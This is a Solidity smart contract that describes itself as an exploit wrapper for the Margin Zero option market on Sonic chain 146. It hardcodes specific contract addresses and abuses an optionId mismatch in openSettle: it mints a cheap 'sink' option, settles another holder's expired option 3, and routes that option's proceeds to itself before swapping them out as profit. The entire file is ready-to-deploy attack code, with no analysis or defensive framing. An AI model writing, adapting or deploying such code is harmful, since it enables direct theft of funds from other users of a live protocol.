// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.26;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IPositionManager {
    function mintPosition(address handler, bytes calldata data) external returns (uint256);
}

interface IOptionMarket {
    struct OptionTicks {
        address _handler;
        address pool;
        address hook;
        int24 tickLower;
        int24 tickUpper;
        uint256 liquidityToUse;
    }
    struct OptionParams {
        OptionTicks[] optionTicks;
        uint256 ttl;
        uint256 maxCostAllowance;
        int24 tickLower;
        int24 tickUpper;
        bool isCall;
    }
    function mintOption(OptionParams calldata) external;
    function ownerOf(uint256) external view returns (address);
    function optionIds() external view returns (uint256);
}

interface IOpenSettlement {
    struct SettleOptionParams {
        uint256 optionId;
        address[] swapper;
        bytes[] swapData;
        uint256[] liquidityToSettle;
    }
    function openSettle(address market, uint256 optionId, SettleOptionParams calldata p) external;
}

interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        int24 tickSpacing;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

/// @title EX-57 Margin Zero OpenSettlement optionId-mismatch executor (Sonic chain 146)
/// @notice Atomic single-tx exploit wrapper. Deploy, then call execute() with >=0.0015 S.
///         Mints cheap LP + sink option NFT, settles victim expired option 3 while
///         redirecting profit to ownerOf(sink), exits all GOGLZ -> wS -> native S.
contract EX57Executor {
    address public immutable owner;

    address constant HANDLER = 0x6a5660a471AE692f4342e167F38697528159fbf5;
    address constant POOL = 0x1f4eFC47e5A5Ab6539d95A76e2dDE6d74462acEa;
    address constant HOOK_1W = 0xDb0Da9A929aC30E123695EEa8E44B1e167213dCb;
    address constant MARKET = 0x76D6253c915721F62DDaDB2491cD10dB1DACD652;
    address constant POSITION_MANAGER = 0xC87520C85c56Eb83122ABA145912A5F7a7f927c5;
    address constant OPEN_SETTLEMENT = 0x7Da345f6c8746d1E3818410846f480De4f17A722;
    address constant SWAPPER_SHADOW = 0x9AC5B1D73011a75C8D34155F69560A7a2a7D33e0;
    address constant SHADOW_ROUTER = 0x5543c6176FEb9B4b179078205d7C29EEa2e2d695;
    address constant GOGLZ = 0x9fDbC3f8Abc05Fa8f3Ad3C17D2F806c1230c4564;
    address constant WS = 0x039e2fB66102314Ce7b64Ce5Ce3E5183bc94aD38;

    uint256 constant OPTION3_LIQ = 20242720515177556895393;
    uint256 constant LP_LIQ = 1e18;
    uint256 constant SINK_LIQ = 1e17;
    uint256 public constant BUY_WS_WEI = 0.0015 ether;

    struct MintPositionParams {
        address pool;
        address hook;
        int24 tickLower;
        int24 tickUpper;
        uint128 liquidity;
    }

    constructor() {
        owner = msg.sender;
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "only owner");
        _;
    }

    receive() external payable {}

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return 0x150b7a02;
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn) internal returns (uint256 out) {
        out = ISwapRouter(SHADOW_ROUTER).exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: tokenIn,
                tokenOut: tokenOut,
                tickSpacing: 100,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
    }

    function execute() external payable onlyOwner returns (uint256 netProfit) {
        require(msg.value >= BUY_WS_WEI, "send >=0.0015 S");

        IWETH(WS).deposit{value: msg.value}();
        IERC20(WS).approve(SHADOW_ROUTER, type(uint256).max);
        uint256 goglzBought = _swap(WS, GOGLZ, BUY_WS_WEI);
        require(goglzBought > 0, "no GOGLZ");

        IERC20(GOGLZ).approve(POSITION_MANAGER, type(uint256).max);
        IERC20(GOGLZ).approve(MARKET, type(uint256).max);

        bytes memory mintData = abi.encode(
            MintPositionParams({pool: POOL, hook: HOOK_1W, tickLower: 8300, tickUpper: 8400, liquidity: 1e18}),
            bytes("")
        );
        IPositionManager(POSITION_MANAGER).mintPosition(HANDLER, mintData);

        IOptionMarket.OptionTicks[] memory ticks = new IOptionMarket.OptionTicks[](1);
        ticks[0] = IOptionMarket.OptionTicks({
            _handler: HANDLER,
            pool: POOL,
            hook: HOOK_1W,
            tickLower: 8300,
            tickUpper: 8400,
            liquidityToUse: SINK_LIQ
        });
        uint256 sinkId = IOptionMarket(MARKET).optionIds() + 1;
        IOptionMarket(MARKET).mintOption(
            IOptionMarket.OptionParams({
                optionTicks: ticks,
                ttl: 86400,
                maxCostAllowance: type(uint256).max,
                tickLower: 8300,
                tickUpper: 8400,
                isCall: true
            })
        );
        require(IOptionMarket(MARKET).optionIds() == sinkId, "sink id");
        require(IOptionMarket(MARKET).ownerOf(sinkId) == address(this), "sink owner");

        address[] memory swappers = new address[](1);
        swappers[0] = SWAPPER_SHADOW;
        bytes[] memory swapDatas = new bytes[](1);
        swapDatas[0] = abi.encode(int24(100), uint256(0));
        uint256[] memory liqs = new uint256[](1);
        liqs[0] = OPTION3_LIQ;
        IOpenSettlement(OPEN_SETTLEMENT).openSettle(
            MARKET,
            sinkId,
            IOpenSettlement.SettleOptionParams({
                optionId: 3,
                swapper: swappers,
                swapData: swapDatas,
                liquidityToSettle: liqs
            })
        );

        uint256 gBal = IERC20(GOGLZ).balanceOf(address(this));
        require(gBal > 0, "no profit");
        IERC20(GOGLZ).approve(SHADOW_ROUTER, type(uint256).max);
        _swap(GOGLZ, WS, gBal);

        uint256 wsBal = IERC20(WS).balanceOf(address(this));
        IWETH(WS).withdraw(wsBal);

        uint256 bal = address(this).balance;
        require(bal > msg.value, "not profitable");
        netProfit = bal - msg.value;
        (bool ok,) = payable(msg.sender).call{value: bal}("");
        require(ok, "S transfer failed");
    }
}
